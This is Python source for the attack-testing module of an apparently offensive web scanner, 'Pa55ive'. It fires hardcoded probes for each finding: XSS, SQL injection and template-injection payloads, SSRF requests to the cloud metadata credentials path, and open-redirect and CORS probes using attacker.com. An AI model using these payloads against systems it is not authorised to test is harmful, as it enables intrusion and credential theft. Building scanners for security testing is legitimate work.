"""
Pa55ive – Attack Tester

Given a Finding and its originating traffic entry, selects and fires the
most appropriate attack payloads:

  XSS                → uses finding.details.attack_vectors (rule-engine-generated)
                       or 4 standard XSS probes
  SSTI               → engine-aware payloads from reflection_detector,
                       falls back to generic if no engine detected
  SQL Injection       → 5 error-based / boolean probes
  CORS               → 3 attacker-controlled Origin values, checks ACAO header
  Open Redirect       → 4 redirect-bypass payloads
  SSRF               → 4 SSRF destination URLs
  Generic / unknown  → fires finding.details.attack_vectors if present,
                       else replays the baseline request once

Every fired request is stored in state.scan_requests and broadcast as a
'scan_request' WS event so results are visible in Traffic Log → Scan Requests.
"""

import datetime
import time
import uuid

import httpx

from modules.reflection_detector import (
    SSTI_PAYLOADS,
    _STACK_TO_ENGINE,
    _SKIP_HEADERS,
    _build_request,
    _detect_context,
    _snippet,
    extract_params,
)

PROBE_TIMEOUT = 12.0

# ── Default payload sets ──────────────────────────────────────────────────────

_XSS_DEFAULT = [
    '<script>alert(1)</script>',
    '"><img src=x onerror=alert(1)>',
    "'><img src=x onerror=alert(1)>",
    '<svg/onload=alert(1)>',
]

_SQLI_PROBES = [
    "' OR '1'='1",
    "' OR 1=1--",
    "\" OR 1=1--",
    "1' ORDER BY 1--",
    "' AND 1=2 UNION SELECT NULL--",
]

_SSTI_GENERIC: list[tuple[str, str]] = [
    ('{{7*7}}',        '49'),
    ('${7*7}',         '49'),
    ('#{7*7}',         '49'),
    ('@(1+2)',          '3'),
    ('<%= 7*7 %>',     '49'),
    ('__${7*7}__::.x', '49'),
]

_SSRF_PROBES = [
    'http://169.254.169.254/latest/meta-data/',
    'http://127.0.0.1:80/',
    'http://[::1]:80/',
    'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
]

_OPEN_REDIRECT_PROBES = [
    'https://attacker.com',
    '//attacker.com',
    '///attacker.com',
    '/\\attacker.com',
]

_CORS_ORIGINS = [
    'https://attacker.com',
    'https://evil.target.com',
    'null',
]


# ── Helpers ───────────────────────────────────────────────────────────────────

def _resolve_param_info(entry: dict, param_name: str) -> dict | None:
    """
    Find the param_info dict for param_name in the entry's extracted params.
    Falls back to the first URL param, then the first body param.
    Returns None if no injectable parameters exist.
    """
    if not param_name:
        # No specific param named in finding — pick first URL param
        for p in extract_params(entry):
            if p['location'] == 'url_param':
                return p
        for p in extract_params(entry):
            if p['location'] in ('body_param', 'json_field'):
                return p
        return None

    for p in extract_params(entry):
        if p['param'] == param_name:
            return p

    # param named but not found in extracted list — build a synthetic url_param entry
    return {
        'param':           param_name,
        'location':        'url_param',
        'original_value':  '',
        'inject_strategy': 'url_param',
    }


def _detect_engine(details: dict, stack_hits: list) -> str:
    """Choose best SSTI engine from finding details or stack hits."""
    # 1. Check if finding details explicitly name an engine
    for key in ('engine', 'template_engine', 'framework'):
        val = details.get(key, '')
        if val:
            for eng in SSTI_PAYLOADS:
                if eng in val.lower():
                    return eng

    # 2. Fall back to stack hits
    for hit in stack_hits:
        tech = hit.get('tech', '')
        if tech in _STACK_TO_ENGINE:
            return _STACK_TO_ENGINE[tech]

    return 'generic'


def _new_id() -> str:
    return str(uuid.uuid4())


async def _fire_and_record(
    entry: dict,
    finding_id: str,
    method: str,
    url: str,
    headers: dict,
    body: str,
    payload: str,
    probe_type: str,
    param: str,
    expected: str | None,
    broadcast=None,
) -> dict:
    """Send one probe, record in state.scan_requests, return result dict."""
    import state

    t0 = time.monotonic()
    status:  int | None = None
    size:    int        = 0
    snippet: str        = ''
    hit:     bool       = False

    try:
        async with httpx.AsyncClient(
            timeout=PROBE_TIMEOUT,
            follow_redirects=True,
            verify=False,
        ) as client:
            resp = await client.request(
                method  = method,
                url     = url,
                headers = headers,
                content = body.encode('utf-8', errors='replace') if body else None,
            )
            resp_body = (await resp.aread()).decode('utf-8', errors='replace')
            status    = resp.status_code
            size      = len(resp_body)

            # Determine hit
            if probe_type == 'ssti' and expected:
                hit     = expected in resp_body
                snippet = _snippet(resp_body, expected)
            elif probe_type == 'cors':
                acao    = resp.headers.get('access-control-allow-origin', '')
                hit     = any(o in acao for o in _CORS_ORIGINS)
                snippet = f"Access-Control-Allow-Origin: {acao}\nAccess-Control-Allow-Credentials: {resp.headers.get('access-control-allow-credentials', '')}"
            else:
                hit     = (payload in resp_body) and (
                    probe_type not in ('xss',) or
                    payload.replace('<', '&lt;') not in resp_body
                )
                snippet = _snippet(resp_body, payload) if payload in resp_body else resp_body[:300]

    except Exception as exc:
        snippet = str(exc)[:200]

    elapsed_ms = int((time.monotonic() - t0) * 1000)

    scan_req = {
        'id':               _new_id(),
        'traffic_id':       entry['id'],
        'finding_id':       finding_id,
        'module':           f'attack_test/{probe_type}',
        'method':           method,
        'url':              url,
        'param':            param,
        'payload':          payload,
        'probe_type':       probe_type,
        'status':           status,
        'response_ms':      elapsed_ms,
        'response_size':    size,
        'response_snippet': snippet,
        'hit':              hit,
        'timestamp':        datetime.datetime.utcnow().isoformat(),
    }

    async with state._lock:
        state.scan_requests.append(scan_req)
        if len(state.scan_requests) > state.MAX_SCAN_REQS:
            state.scan_requests[:] = state.scan_requests[-state.MAX_SCAN_REQS:]

    if broadcast:
        await broadcast({'type': 'scan_request', 'data': {'item': scan_req}})

    return scan_req


async def _probe_with_payload(
    entry: dict,
    finding_id: str,
    param_info: dict | None,
    payload: str,
    probe_type: str,
    expected: str | None = None,
    broadcast=None,
) -> dict:
    """Build request for one payload and fire it."""
    if param_info:
        method, url, headers, body = _build_request(entry, param_info, payload)
    else:
        # No injectable param — replay original request unchanged
        url     = entry.get('url', '')
        method  = entry.get('method', 'GET')
        body    = entry.get('request_body', '') or ''
        headers_raw = dict(entry.get('request_headers', {}))
        headers = {k: v for k, v in headers_raw.items() if k.lower() not in _SKIP_HEADERS}
        headers.setdefault('User-Agent', 'Pa55ive/1.0')

    param = param_info['param'] if param_info else '(none)'
    return await _fire_and_record(
        entry, finding_id,
        method, url, headers, body,
        payload, probe_type, param, expected,
        broadcast=broadcast,
    )


async def _test_cors(entry: dict, finding: dict, broadcast=None) -> list[dict]:
    """Test CORS by sending probes with attacker-controlled Origin headers."""
    results = []
    url         = entry.get('url', '')
    method      = entry.get('method', 'GET')
    body        = entry.get('request_body', '') or ''
    headers_raw = dict(entry.get('request_headers', {}))
    base_headers = {k: v for k, v in headers_raw.items() if k.lower() not in _SKIP_HEADERS}
    base_headers.setdefault('User-Agent', 'Pa55ive/1.0')

    for origin in _CORS_ORIGINS:
        h = dict(base_headers)
        h['Origin'] = origin
        r = await _fire_and_record(
            entry, finding['id'],
            method, url, h, body,
            payload=origin, probe_type='cors',
            param='Origin header',
            expected=None,
            broadcast=broadcast,
        )
        results.append(r)

    return results


# ── Public API ────────────────────────────────────────────────────────────────

async def run_attack_test(
    finding:    dict,
    entry:      dict,
    stack_hits: list | None = None,
    broadcast=None,
) -> list[dict]:
    """
    Fire recommended attack probes for a finding.
    Returns list[probe_result] dicts.
    Each result is also stored in state.scan_requests and broadcast via WS.
    """
    attack    = finding.get('attack', '').lower()
    details   = finding.get('details', {})
    param_name = details.get('param', '')
    param_info = _resolve_param_info(entry, param_name)

    if broadcast:
        await broadcast({
            'type': 'attack_test_start',
            'data': {'finding_id': finding['id'], 'attack': finding.get('attack', '')},
        })

    results: list[dict] = []

    # ── XSS ──────────────────────────────────────────────────────────────────
    if 'xss' in attack or 'cross-site' in attack or 'script' in attack:
        payloads = (details.get('attack_vectors') or []) or _XSS_DEFAULT
        for payload in payloads[:6]:
            r = await _probe_with_payload(
                entry, finding['id'], param_info, payload, 'xss',
                broadcast=broadcast,
            )
            results.append(r)

    # ── SSTI ─────────────────────────────────────────────────────────────────
    elif 'ssti' in attack or 'template' in attack:
        engine = _detect_engine(details, stack_hits or [])
        probes = list(SSTI_PAYLOADS.get(engine, _SSTI_GENERIC))
        for payload, expected in probes[:5]:
            r = await _probe_with_payload(
                entry, finding['id'], param_info, payload, 'ssti',
                expected=expected, broadcast=broadcast,
            )
            results.append(r)
            if r.get('hit'):
                break

    # ── SQLi ─────────────────────────────────────────────────────────────────
    elif 'sql' in attack or 'sqli' in attack or 'injection' in attack:
        for payload in _SQLI_PROBES:
            r = await _probe_with_payload(
                entry, finding['id'], param_info, payload, 'sqli',
                broadcast=broadcast,
            )
            results.append(r)

    # ── CORS ─────────────────────────────────────────────────────────────────
    elif 'cors' in attack:
        results = await _test_cors(entry, finding, broadcast=broadcast)

    # ── SSRF ─────────────────────────────────────────────────────────────────
    elif 'ssrf' in attack or 'request forgery' in attack:
        for dest in _SSRF_PROBES:
            r = await _probe_with_payload(
                entry, finding['id'], param_info, dest, 'ssrf',
                broadcast=broadcast,
            )
            results.append(r)

    # ── Open Redirect ─────────────────────────────────────────────────────────
    elif 'redirect' in attack:
        for dest in _OPEN_REDIRECT_PROBES:
            r = await _probe_with_payload(
                entry, finding['id'], param_info, dest, 'open_redirect',
                broadcast=broadcast,
            )
            results.append(r)

    # ── Generic / unknown ─────────────────────────────────────────────────────
    else:
        vectors = details.get('attack_vectors', [])
        if vectors:
            for payload in vectors[:4]:
                r = await _probe_with_payload(
                    entry, finding['id'], param_info, payload, 'generic',
                    broadcast=broadcast,
                )
                results.append(r)
        else:
            # Baseline replay — just confirm the endpoint still responds
            r = await _probe_with_payload(
                entry, finding['id'], param_info,
                payload=entry.get('request_body', '') or '',
                probe_type='baseline',
                broadcast=broadcast,
            )
            results.append(r)

    if broadcast:
        hit_count = sum(1 for r in results if r.get('hit'))
        await broadcast({
            'type': 'attack_test_done',
            'data': {
                'finding_id': finding['id'],
                'total':      len(results),
                'hits':       hit_count,
            },
        })

    return results
